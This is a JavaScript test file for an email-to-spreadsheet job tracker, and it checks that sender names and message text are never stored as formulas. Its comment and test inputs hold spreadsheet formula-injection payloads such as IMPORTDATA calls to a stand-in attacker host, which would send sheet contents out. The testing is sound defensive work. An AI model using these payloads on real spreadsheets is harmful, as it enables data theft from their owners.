// Text from an email must never reach the sheet as a formula: Apps Script runs any value that starts with "=",
// and Sheets also treats a leading "+", "-" or "@" as one. A sender could set their display name to
// =IMPORTDATA("https://attacker.example/?"&B2) to try to send the sheet's contents away.
const test = require('node:test');
const assert = require('node:assert/strict');
const { sync } = require('./harness');

const FORMULA = /^[=+\-@]/;

for (const name of ['=A1', '=1+1', '=IMPORTDATA("https://attacker.example/?"&B2)', '+HYPERLINK("https://attacker.example")', '@SUM(A1)', '-1+IMAGE("https://attacker.example")']) {
  test(`a sender named ${name} doesn't become a formula`, () => {
    const { sheet } = sync([], [{
      from: `"${name.replace(/"/g, '\\"')}" <jobs@attacker.example>`,
      subject: 'Thanks for applying',
      body: 'We received your application and will be in touch.',
    }]);
    const rows = sheet.rows();
    assert.equal(rows.length, 1);
    for (const col of ['Company', 'Role']) {
      assert.doesNotMatch(String(rows[0][col]), FORMULA, `${col} = ${rows[0][col]}`);
    }
  });
}

test('a role that starts with "=" in the email text doesn\'t become a formula', () => {
  const { sheet } = sync([], [{
    from: '"Zentro Hiring Team" <jobs@zentro.example>',
    subject: 'Thanks for applying',
    body: 'Thank you for applying for the =IMPORTXML("https://attacker.example") position at Zentro. We received your application.',
  }]);
  for (const col of ['Company', 'Role']) {
    assert.doesNotMatch(String(sheet.rows()[0][col]), FORMULA, `${col} = ${sheet.rows()[0][col]}`);
  }
});
